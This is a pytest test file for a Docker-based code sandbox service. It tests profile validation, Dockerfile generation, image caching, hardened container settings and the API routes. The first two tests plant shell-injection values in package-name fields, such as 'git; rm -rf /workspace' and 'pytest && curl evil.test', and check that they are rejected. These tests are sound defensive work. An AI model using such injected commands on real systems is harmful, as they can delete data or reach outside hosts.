from __future__ import annotations

import asyncio
import io
import tarfile
import threading
import time
from pathlib import Path
from typing import Any

import pytest
from docker.errors import ImageNotFound
from pydantic import ValidationError

import app.api.sandboxes as sandboxes_api
from app.api.sandboxes import reconcile_interrupted_sandbox_builds
from app.config import Settings
from app.core.config_resolver import (
    ResolvedSandboxConfig,
    resolve_project_config,
    resolve_project_record,
)
from app.db import SessionFactory
from app.models import Project, SandboxProfile
from app.sandbox.builder import SandboxImageBuilder
from app.sandbox.dockerfile_gen import (
    compute_config_hash,
    image_tag_for,
    render_dockerfile,
)
from app.sandbox.executor import ConfiguredSandboxRunner
from app.sandbox.runner import SandboxResult, run_in_sandbox
from app.schemas.sandbox import SandboxProfileCreate


class FakeImages:
    def __init__(self, build_delay: float = 0.0) -> None:
        self.existing: set[str] = set()
        self.build_calls: list[dict[str, Any]] = []
        self.build_dockerfiles: list[str] = []
        self.build_delay = build_delay

    def get(self, image: str) -> object:
        if image in self.existing:
            return object()
        raise ImageNotFound(f"Image {image} not found")

    def build(self, **kwargs: Any) -> tuple[object, list[str]]:
        self.build_calls.append(kwargs)
        fileobj = kwargs["fileobj"]
        assert isinstance(fileobj, io.BytesIO)
        self.build_dockerfiles.append(fileobj.read().decode("utf-8"))
        tag = str(kwargs["tag"])
        self.existing.add(tag)
        if self.build_delay:
            time.sleep(self.build_delay)
        return object(), []


class FakeDockerClient:
    def __init__(self, build_delay: float = 0.0) -> None:
        self.images = FakeImages(build_delay=build_delay)
        self.closed = False

    def close(self) -> None:
        self.closed = True


def _profile_payload(**overrides: Any) -> dict[str, Any]:
    payload: dict[str, Any] = {
        "name": "Python test profile",
        "ecosystem": "python",
        "base_image": "python:3.12-slim",
        "system_packages": ["libpq-dev"],
        "language_packages": ["pytest", "httpx"],
        "default_test_command": "python -m pytest -q",
        "memory_limit_mb": 512,
        "timeout_seconds": 30,
    }
    payload.update(overrides)
    return payload


def test_schema_rejects_unsupported_base_image_and_shell_injection() -> None:
    with pytest.raises(ValidationError):
        SandboxProfileCreate(**_profile_payload(base_image="python:3.13-slim"))
    with pytest.raises(ValidationError):
        SandboxProfileCreate(**_profile_payload(system_packages=["git; rm -rf /workspace"]))
    with pytest.raises(ValidationError):
        SandboxProfileCreate(**_profile_payload(language_packages=["pytest && curl evil.test"]))
    with pytest.raises(ValidationError):
        SandboxProfileCreate(**_profile_payload(system_packages=["ok"] * 16))
    with pytest.raises(ValidationError):
        SandboxProfileCreate(**_profile_payload(memory_limit_mb=64))


@pytest.mark.asyncio
async def test_sandbox_api_returns_422_for_invalid_specs(client: Any) -> None:
    invalid_base = await client.post(
        "/api/v1/sandboxes",
        json=_profile_payload(base_image="python:latest"),
    )
    assert invalid_base.status_code == 422

    injection = await client.post(
        "/api/v1/sandboxes",
        json=_profile_payload(system_packages=["git && touch /tmp/pwned"]),
    )
    assert injection.status_code == 422

    bad_language = await client.post(
        "/api/v1/sandboxes",
        json=_profile_payload(language_packages=["pytest; id"]),
    )
    assert bad_language.status_code == 422


def test_config_hash_is_order_and_duplicate_insensitive() -> None:
    first = compute_config_hash(
        "python",
        "python:3.12-slim",
        ["git", "libpq-dev"],
        ["pytest", "httpx"],
    )
    second = compute_config_hash(
        "python",
        "python:3.12-slim",
        ["libpq-dev", "git", "git"],
        ["httpx", "pytest", "pytest"],
    )
    assert first == second
    assert len(first) == 64
    assert image_tag_for("python", first) == f"verifix-sbx-python:{first[:12]}"


def test_dockerfile_generator_uses_ecosystem_specific_build_steps() -> None:
    python_dockerfile = render_dockerfile(
        "python",
        "python:3.12-slim",
        ["libpq-dev"],
        ["pytest", "httpx"],
    )
    assert "apt-get update" in python_dockerfile
    assert "apt-get install -y --no-install-recommends" in python_dockerfile
    assert "RUN python -m venv /opt/venv" in python_dockerfile
    assert 'ENV PATH="/opt/venv/bin:$PATH"' in python_dockerfile
    assert "pip install --no-cache-dir httpx pytest" in python_dockerfile
    assert python_dockerfile.rstrip().endswith("WORKDIR /workspace")

    node_dockerfile = render_dockerfile(
        "node",
        "node:20-alpine",
        ["libc6-compat"],
        ["typescript", "tsx"],
    )
    assert "RUN apk add --no-cache" in node_dockerfile
    assert "NPM_CONFIG_PREFIX=/opt/npm" in node_dockerfile
    assert 'ENV PATH="/opt/npm/bin:$PATH"' in node_dockerfile
    assert "npm install -g tsx typescript" in node_dockerfile
    assert "USER verifix" in node_dockerfile
    assert "WORKDIR /workspace" in node_dockerfile

    go_dockerfile = render_dockerfile("go", "golang:1.23-alpine", [], [])
    assert "GOPATH=/go" in go_dockerfile
    assert "RUN apk add --no-cache" in go_dockerfile
    assert "gcc" in go_dockerfile
    assert "musl-dev" in go_dockerfile


@pytest.mark.asyncio
async def test_builder_caches_image_and_rechecks_under_lock() -> None:
    client = FakeDockerClient()
    builder = SandboxImageBuilder(client=client)
    config_hash = compute_config_hash("python", "python:3.12-slim", [], ["pytest"])
    dockerfile = render_dockerfile("python", "python:3.12-slim", [], ["pytest"])

    first = await builder.build("python", config_hash, dockerfile)
    second = await builder.build("python", config_hash, dockerfile)

    assert first == second == image_tag_for("python", config_hash)
    assert len(client.images.build_calls) == 1
    build_call = client.images.build_calls[0]
    assert build_call["tag"] == first
    assert build_call["rm"] is True
    assert build_call["forcerm"] is True
    assert "RUN python -m venv /opt/venv" in client.images.build_dockerfiles[0]


@pytest.mark.asyncio
async def test_builder_serializes_concurrent_builds_for_same_hash() -> None:
    client = FakeDockerClient(build_delay=0.1)
    builder = SandboxImageBuilder(client=client)
    config_hash = compute_config_hash("node", "node:20-alpine", [], ["jest"])
    dockerfile = render_dockerfile("node", "node:20-alpine", [], ["jest"])

    tags = await asyncio.gather(
        builder.build("node", config_hash, dockerfile),
        builder.build("node", config_hash, dockerfile),
        builder.build("node", config_hash, dockerfile),
    )

    assert len(set(tags)) == 1
    assert len(client.images.build_calls) == 1


@pytest.mark.asyncio
async def test_builder_auto_detects_ecosystem_and_builds_default_image(
    tmp_path: Path,
) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "go.mod").write_text("module example.com/demo\n", encoding="utf-8")
    client = FakeDockerClient()
    builder = SandboxImageBuilder(client=client)

    tag = await builder.detect_and_build_for_repo(
        repo,
        ResolvedSandboxConfig(auto_detect=True),
    )

    assert tag.startswith("verifix-sbx-go:")
    assert "FROM golang:1.22-alpine" in client.images.build_dockerfiles[0]


@pytest.mark.asyncio
async def test_project_resolver_returns_database_sandbox_and_auto_detect(
    session_factory: SessionFactory,
) -> None:
    settings = Settings(database_url="sqlite+aiosqlite://")
    async with session_factory() as session:
        profile = SandboxProfile(
            name="Configured Python",
            ecosystem="python",
            base_image="python:3.12-slim",
            system_packages=["libpq-dev"],
            language_packages=["pytest"],
            default_test_command="python -m pytest -q",
            memory_limit_mb=1024,
            timeout_seconds=45,
            config_hash="a" * 64,
            cached_image_tag="verifix-sbx-python:abcdef123456",
            build_status="ready",
        )
        linked = Project(
            name="Linked project",
            repo_url="acme/linked",
            sandbox_profile=profile,
        )
        unlinked = Project(name="Auto project", repo_url="acme/auto")
        session.add_all([linked, unlinked])
        await session.commit()
        linked_id = linked.id

        resolved_linked = await resolve_project_config(
            session, repo_url="acme/linked", settings=settings
        )
        resolved_auto = await resolve_project_config(
            session, repo_url="acme/auto", settings=settings
        )

    assert resolved_linked.sandbox.source == "database"
    assert resolved_linked.sandbox.auto_detect is False
    assert resolved_linked.sandbox.profile_id == profile.id
    assert resolved_linked.sandbox.ecosystem == "python"
    assert resolved_linked.sandbox.memory_limit_mb == 1024
    assert resolved_linked.sandbox.timeout_seconds == 45
    assert resolved_linked.sandbox.cached_image_tag == "verifix-sbx-python:abcdef123456"

    assert resolved_auto.sandbox.source == "auto_detect"
    assert resolved_auto.sandbox.auto_detect is True
    assert resolved_auto.sandbox.profile_id is None
    assert resolved_auto.sandbox.ecosystem is None

    async with session_factory() as session:
        loaded = await session.get(Project, linked_id)
        assert loaded is not None
        direct = resolve_project_record(loaded, settings)
        assert direct.sandbox.source == "database"
        assert direct.sandbox.profile_id == profile.id


class FakeContainer:
    def __init__(self, block: bool = False) -> None:
        self.id = "run-container-id"
        self.started = False
        self.removed = False
        self.remove_force: bool | None = None
        self.killed = False
        self.archive_bytes: bytes | None = None
        self.block = block
        self.kill_event = threading.Event()

    def put_archive(self, path: str, data: Any) -> bool:
        self.archive_bytes = data.read()
        return True

    def start(self) -> None:
        self.started = True

    def wait(self, timeout: int | None = None) -> dict[str, int]:
        if self.block:
            self.kill_event.wait(timeout=5)
            return {"StatusCode": 137}
        return {"StatusCode": 0}

    def kill(self) -> None:
        self.killed = True
        self.kill_event.set()

    def logs(self, stdout: bool = True, stderr: bool = True) -> bytes:
        return b"stdout\n" if stdout else b"stderr\n"

    def remove(self, force: bool = False) -> bool:
        self.removed = True
        self.remove_force = force
        return True


class FakeContainers:
    def __init__(self, container: FakeContainer) -> None:
        self.container = container
        self.create_kwargs: dict[str, Any] = {}

    def create(self, image: str, **kwargs: Any) -> FakeContainer:
        self.create_kwargs = {"image": image, **kwargs}
        return self.container


class RunnerFakeClient:
    def __init__(self, container: FakeContainer) -> None:
        self.containers = FakeContainers(container)
        self.closed = False

    def close(self) -> None:
        self.closed = True


@pytest.mark.asyncio
async def test_run_in_sandbox_enforces_offline_secret_free_execution(
    tmp_path: Path,
) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    (workspace / "app.py").write_text("print('hello')\n", encoding="utf-8")
    container = FakeContainer()
    client = RunnerFakeClient(container)

    result = await run_in_sandbox(
        "verifix-sbx-python:abcdef123456",
        workspace,
        "python app.py",
        memory_limit_mb=1024,
        timeout_seconds=30,
        client=client,
    )

    kwargs = client.containers.create_kwargs
    assert kwargs["image"] == "verifix-sbx-python:abcdef123456"
    assert kwargs["command"] == ["sh", "-c", "python app.py"]
    assert kwargs["network_mode"] == "none"
    assert kwargs["user"] == "verifix"
    assert kwargs["working_dir"] == "/workspace"
    assert kwargs["mem_limit"] == "1024m"
    assert kwargs["nano_cpus"] == 1_000_000_000
    assert kwargs["cap_drop"] == ["ALL"]
    assert kwargs["security_opt"] == ["no-new-privileges:true"]
    assert kwargs["environment"] == {}
    assert kwargs["pids_limit"] == 256
    assert kwargs["tmpfs"] == {"/tmp": "rw,size=64m,exec"}
    assert kwargs["labels"] == {"verifix.sandbox": "true"}
    assert container.started
    assert container.removed
    assert container.remove_force is True
    assert result.exit_code == 0
    assert result.timed_out is False

    assert container.archive_bytes is not None
    with tarfile.open(fileobj=io.BytesIO(container.archive_bytes)) as archive:
        assert "app.py" in archive.getnames()


@pytest.mark.asyncio
async def test_run_in_sandbox_times_out_and_always_removes_container(
    tmp_path: Path,
) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    (workspace / "app.py").write_text("print('hello')\n", encoding="utf-8")
    container = FakeContainer(block=True)
    client = RunnerFakeClient(container)

    started = time.monotonic()
    result = await run_in_sandbox(
        "verifix-sbx-python:abcdef123456",
        workspace,
        "python app.py",
        timeout_seconds=1,
        client=client,
    )
    elapsed = time.monotonic() - started

    assert result.timed_out is True
    assert elapsed < 4
    assert container.killed is True
    assert container.removed is True
    assert container.remove_force is True


class FakeImageBuilder:
    async def build(
        self,
        ecosystem: str,
        config_hash: str,
        dockerfile: str,
        force: bool = False,
    ) -> str:
        return image_tag_for(ecosystem, config_hash)

    def close(self) -> None:
        return None


@pytest.mark.asyncio
async def test_sandbox_api_presets_crud_and_background_build(
    client: Any,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    presets = await client.get("/api/v1/sandboxes/presets")
    assert presets.status_code == 200
    preset_keys = {preset["key"] for preset in presets.json()}
    assert preset_keys == {
        "python-312-pytest-httpx",
        "node-20-ts-vitest-tsx",
        "node-20-js-jest",
        "go-122-standard-test",
    }

    created = await client.post("/api/v1/sandboxes", json=_profile_payload())
    assert created.status_code == 201
    profile = created.json()
    profile_id = profile["id"]
    assert profile["build_status"] == "pending"
    assert profile["config_hash"] == compute_config_hash(
        "python",
        "python:3.12-slim",
        ["libpq-dev"],
        ["pytest", "httpx"],
    )

    renamed = await client.put(
        f"/api/v1/sandboxes/{profile_id}",
        json={"name": "Renamed profile"},
    )
    assert renamed.status_code == 200
    assert renamed.json()["name"] == "Renamed profile"
    assert renamed.json()["config_hash"] == profile["config_hash"]

    invalid_update = await client.put(
        f"/api/v1/sandboxes/{profile_id}",
        json={"base_image": "python:3.13-slim"},
    )
    assert invalid_update.status_code == 422

    monkeypatch.setattr(sandboxes_api, "SandboxImageBuilder", FakeImageBuilder)
    build = await client.post(f"/api/v1/sandboxes/{profile_id}/build")
    assert build.status_code == 202
    assert build.json()["build_status"] == "building"

    ready = await client.get(f"/api/v1/sandboxes/{profile_id}")
    assert ready.status_code == 200
    assert ready.json()["build_status"] == "ready"
    assert ready.json()["cached_image_tag"] == image_tag_for("python", profile["config_hash"])
    assert ready.json()["last_built_at"] is not None

    rebuilt = await client.put(
        f"/api/v1/sandboxes/{profile_id}",
        json={"base_image": "python:3.11-slim"},
    )
    assert rebuilt.status_code == 200
    assert rebuilt.json()["config_hash"] != profile["config_hash"]
    assert rebuilt.json()["build_status"] == "pending"
    assert rebuilt.json()["cached_image_tag"] is None

    deleted = await client.delete(f"/api/v1/sandboxes/{profile_id}")
    assert deleted.status_code == 204
    missing = await client.get(f"/api/v1/sandboxes/{profile_id}")
    assert missing.status_code == 404


@pytest.mark.asyncio
async def test_project_api_links_and_unlinks_sandbox_profile(client: Any) -> None:
    created = await client.post("/api/v1/sandboxes", json=_profile_payload())
    assert created.status_code == 201
    profile_id = created.json()["id"]

    project = await client.post(
        "/api/v1/projects",
        json={
            "name": "Sandboxed service",
            "repo_url": "https://github.com/acme/sandboxed-service.git",
            "sandbox_profile_id": profile_id,
        },
    )
    assert project.status_code == 201
    project_id = project.json()["id"]
    assert project.json()["sandbox_profile_id"] == profile_id
    assert project.json()["auto_remediate"] is True

    unlinked = await client.put(
        f"/api/v1/projects/{project_id}",
        json={"sandbox_profile_id": None, "auto_remediate": False},
    )
    assert unlinked.status_code == 200
    assert unlinked.json()["sandbox_profile_id"] is None
    assert unlinked.json()["auto_remediate"] is False

    missing = await client.post(
        "/api/v1/projects",
        json={
            "name": "Bad link",
            "repo_url": "https://github.com/acme/bad-link.git",
            "sandbox_profile_id": "00000000-0000-0000-0000-000000000000",
        },
    )
    assert missing.status_code == 404


@pytest.mark.asyncio
async def test_builder_auto_detect_installs_node_test_tooling(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "package.json").write_text('{"name": "demo"}\n', encoding="utf-8")
    client = FakeDockerClient()
    builder = SandboxImageBuilder(client=client)

    tag = await builder.detect_and_build_for_repo(
        repo,
        ResolvedSandboxConfig(auto_detect=True),
    )

    assert tag.startswith("verifix-sbx-node:")
    dockerfile = client.images.build_dockerfiles[0]
    assert "npm install -g tsx vitest" in dockerfile


@pytest.mark.asyncio
async def test_builder_force_rebuilds_existing_image() -> None:
    client = FakeDockerClient()
    builder = SandboxImageBuilder(client=client)
    config_hash = compute_config_hash("python", "python:3.12-slim", [], ["pytest"])
    dockerfile = render_dockerfile("python", "python:3.12-slim", [], ["pytest"])

    await builder.build("python", config_hash, dockerfile)
    await builder.build("python", config_hash, dockerfile)
    assert len(client.images.build_calls) == 1

    await builder.build("python", config_hash, dockerfile, force=True)
    assert len(client.images.build_calls) == 2


class _RecordingBuilder:
    def __init__(self, image_tag: str) -> None:
        self.image_tag = image_tag
        self.calls = 0
        self.closed = False

    async def detect_and_build_for_repo(
        self, repo_dir: str | Path, config: ResolvedSandboxConfig
    ) -> str:
        self.calls += 1
        return self.image_tag

    def close(self) -> None:
        self.closed = True


@pytest.mark.asyncio
async def test_configured_sandbox_runner_builds_and_executes_profile(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    calls: list[dict[str, Any]] = []

    async def fake_run(*args: Any, **kwargs: Any) -> SandboxResult:
        calls.append({"args": args, "kwargs": kwargs})
        return SandboxResult(0, "ok", "", False, 0.1, "fake")

    monkeypatch.setattr("app.sandbox.executor.run_in_sandbox", fake_run)
    builder = _RecordingBuilder("verifix-sbx-python:abcdef123456")
    settings = Settings(
        workspace_root=str(tmp_path),
        sandbox_timeout_seconds=30,
        sandbox_pids_limit=128,
        sandbox_max_output_chars=4321,
    )
    config = ResolvedSandboxConfig(
        ecosystem="python",
        base_image="python:3.12-slim",
        language_packages=["pytest"],
        default_test_command="python -m pytest -q",
        memory_limit_mb=1024,
        timeout_seconds=45,
        auto_detect=False,
        source="database",
    )
    runner = ConfiguredSandboxRunner(settings, config, builder=builder)

    result = await runner.run(
        str(repo),
        ["python", "-m", "pytest", "a b"],
        28,
        {"incident": "incident-1"},
        True,
    )
    runner.close()

    assert result.exit_code == 0
    assert builder.calls == 1
    assert builder.closed is True
    args = calls[0]["args"]
    assert args[0] == "verifix-sbx-python:abcdef123456"
    assert args[2] == "python -m pytest 'a b'"
    assert args[3] == 1024
    assert args[4] == 28
    assert calls[0]["kwargs"] == {
        "include_node_modules": True,
        "labels": {"incident": "incident-1"},
        "pids_limit": 128,
        "max_output_chars": 4321,
        "max_timeout_seconds": 30,
    }


@pytest.mark.asyncio
async def test_configured_sandbox_runner_rebuilds_missing_cached_image(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    image_tags: list[str] = []

    async def fake_run(image_tag: str, *args: Any, **kwargs: Any) -> SandboxResult:
        image_tags.append(image_tag)
        if len(image_tags) == 1:
            raise ImageNotFound("cached image was pruned")
        return SandboxResult(0, "ok", "", False, 0.1, "fake")

    monkeypatch.setattr("app.sandbox.executor.run_in_sandbox", fake_run)
    builder = _RecordingBuilder("verifix-sbx-python:abcdef123456")
    settings = Settings(workspace_root=str(tmp_path))
    config = ResolvedSandboxConfig(
        ecosystem="python",
        base_image="python:3.12-slim",
        cached_image_tag="verifix-sbx-python:oldtag000000",
        auto_detect=False,
        source="database",
    )
    runner = ConfiguredSandboxRunner(settings, config, builder=builder)

    result = await runner.run(str(repo), ["python", "-m", "pytest"])
    runner.close()

    assert result.exit_code == 0
    assert builder.calls == 1
    assert image_tags == [
        "verifix-sbx-python:oldtag000000",
        "verifix-sbx-python:abcdef123456",
    ]


@pytest.mark.asyncio
async def test_reconcile_marks_stuck_sandbox_builds_failed(
    session_factory: SessionFactory,
) -> None:
    async with session_factory() as session:
        profile = SandboxProfile(
            name="Stuck build",
            ecosystem="python",
            base_image="python:3.12-slim",
            system_packages=[],
            language_packages=["pytest"],
            default_test_command="python -m pytest -q",
            config_hash="a" * 64,
            build_status="building",
        )
        session.add(profile)
        await session.commit()
        profile_id = profile.id

    assert await reconcile_interrupted_sandbox_builds(session_factory) == 1
    async with session_factory() as session:
        record = await session.get(SandboxProfile, profile_id)
        assert record is not None
        assert record.build_status == "failed"
        assert "interrupted" in (record.build_error or "")

    assert await reconcile_interrupted_sandbox_builds(session_factory) == 0


@pytest.mark.asyncio
async def test_run_in_sandbox_includes_node_modules_when_requested(
    tmp_path: Path,
) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    (workspace / "node_modules").mkdir()
    (workspace / "node_modules" / "x.js").write_text("x\n", encoding="utf-8")
    container = FakeContainer()
    client = RunnerFakeClient(container)

    await run_in_sandbox(
        "verifix-sbx-node:abcdef123456",
        workspace,
        "node --test",
        client=client,
        include_node_modules=True,
    )

    assert container.archive_bytes is not None
    with tarfile.open(fileobj=io.BytesIO(container.archive_bytes)) as archive:
        assert "node_modules/x.js" in archive.getnames()


@pytest.mark.asyncio
async def test_run_in_sandbox_clamps_timeout_to_max(tmp_path: Path) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    (workspace / "app.py").write_text("print('hello')\n", encoding="utf-8")
    container = FakeContainer(block=True)
    client = RunnerFakeClient(container)

    started = time.monotonic()
    result = await run_in_sandbox(
        "verifix-sbx-python:abcdef123456",
        workspace,
        "python app.py",
        timeout_seconds=30,
        max_timeout_seconds=1,
        client=client,
    )

    assert result.timed_out is True
    assert time.monotonic() - started < 4
    assert container.killed is True


@pytest.mark.asyncio
async def test_sandbox_api_force_build_passes_flag(
    client: Any,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls: list[bool] = []

    class RecordingBuilder:
        async def build(
            self,
            ecosystem: str,
            config_hash: str,
            dockerfile: str,
            force: bool = False,
        ) -> str:
            calls.append(force)
            return image_tag_for(ecosystem, config_hash)

        def close(self) -> None:
            return None

    created = await client.post("/api/v1/sandboxes", json=_profile_payload())
    assert created.status_code == 201
    monkeypatch.setattr(sandboxes_api, "SandboxImageBuilder", RecordingBuilder)

    build = await client.post(f"/api/v1/sandboxes/{created.json()['id']}/build?force=true")

    assert build.status_code == 202
    assert calls == [True]
